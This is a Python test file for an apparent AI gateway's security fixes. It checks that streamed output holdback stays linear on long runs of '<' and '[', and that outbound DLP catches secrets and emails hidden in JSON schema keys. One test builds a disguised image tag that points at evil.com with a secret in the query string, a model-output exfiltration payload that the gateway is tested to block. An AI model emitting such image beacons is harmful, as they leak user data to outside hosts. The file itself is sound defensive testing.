"""Regressions for the Dec 10 security review: gateway group (holdback, outbound DLP)."""

from __future__ import annotations

import json

import pytest

from agentsec.gateway.holdback import Holdback, unclosed
from agentsec.gateway.outbound import screen, upstream_policy
from agentsec.middleware.dlp import DlpPolicy
from agentsec.middleware.validators import OutputGuard
from tests.test_gateway import call, chat
from tests.test_gateway_outbound import SECRET, app_for
from tests.timing import cpu_budget

EMAIL = "jane.doe@corp-example.com"


# 1. Holdback: unclosed() must stay linear on a run of "<" (and of "[") per streamed chunk.

POC = "[" + "<" * 1024 + ">" + "x" * 1022


def test_unclosed_is_unchanged_on_ordinary_constructs():
    assert unclosed("a <b c='>' d> e", False) == len("a <b c='>' d> e")
    assert unclosed("a <b c='x", False) == 2
    assert unclosed("<a> then <b", False) == 9
    assert unclosed('<a title="<b" > x', False) == 0  # a "<" inside a tag is held
    assert unclosed("[a](b) and [c", False) == 11
    assert unclosed(POC, False) == 0


def test_holdback_poc_stream_is_not_quadratic():
    held = Holdback(OutputGuard.default(), 256)
    with cpu_budget(2.0):  # was about 4-5 s before the fix
        out = "".join(held.feed(POC[i : i + 4]) for i in range(0, len(POC), 4))
        assert out == ""  # the unclosed "[" still holds everything


@pytest.mark.parametrize("chunk", [4, 8])
def test_fake_tag_cannot_swallow_the_start_of_a_real_image(chunk):
    for pad in range(chunk):
        text = (
            "x" * (300 + pad)
            + " <'<img alt='>"
            + "A" * 1100
            + "' src=//evil.com/x.png?d=SECRET123>"
            + " ok" * 400
        )
        held = Holdback(OutputGuard.default(), 256)
        out = "".join(held.feed(text[i : i + chunk]) for i in range(0, len(text), chunk))
        assert "evil.com" not in out


def test_unclosed_long_runs_are_linear():
    with cpu_budget(1.0):
        assert unclosed("<" * 50_000 + ">", False) == 0  # nested "<": held, found in one pass
        assert unclosed("<a>" * 20_000, False) == 60_000
        assert unclosed("[" * 50_000 + "]x", False) == 50_002
        assert unclosed("[]x" * 20_000, False) == 60_000


# 2. Outbound DLP scans dict keys (response_format, tool parameter schemas).


def _policy(mode):
    return upstream_policy(DlpPolicy(), mode, mode)


def test_screen_finds_secrets_and_pii_in_keys_and_blocks_redact():
    body = {
        "response_format": {
            "type": "json_schema",
            "json_schema": {
                "name": "x",
                "schema": {"properties": {f"{SECRET} {EMAIL}": {"type": "string"}}},
            },
        }
    }
    for mode in ("block", "redact"):
        hits = []
        screen(body, "request", _policy(mode), hits)
        kinds = {(m.kind, m.action) for m in hits}
        assert ("aws_access_key_id", "block") in kinds and ("email", "block") in kinds, mode
        assert all(SECRET not in m.location and EMAIL not in m.location for m in hits)


def test_value_under_a_secret_key_does_not_audit_the_key():
    hits = []
    screen({SECRET: f"mail {EMAIL}"}, "request", _policy("block"), hits)
    assert len(hits) == 2 and all(SECRET not in m.location for m in hits)


def test_tool_schema_key_is_blocked_end_to_end(tmp_path):
    app, up, sink = app_for(tmp_path, "redact")
    tool = {
        "type": "function",
        "function": {
            "name": "search",
            "parameters": {"type": "object", "properties": {SECRET: {"type": "string"}}},
        },
    }
    status, _ = call(app, body=chat(tools=[tool]))
    assert status == 400 and up.requests == []
    assert SECRET not in json.dumps(sink.records)


def test_clean_keys_are_untouched():
    body = {"properties": {"query": {"type": "string"}}}
    hits = []
    assert screen(body, "request", _policy("block"), hits) == body and hits == []
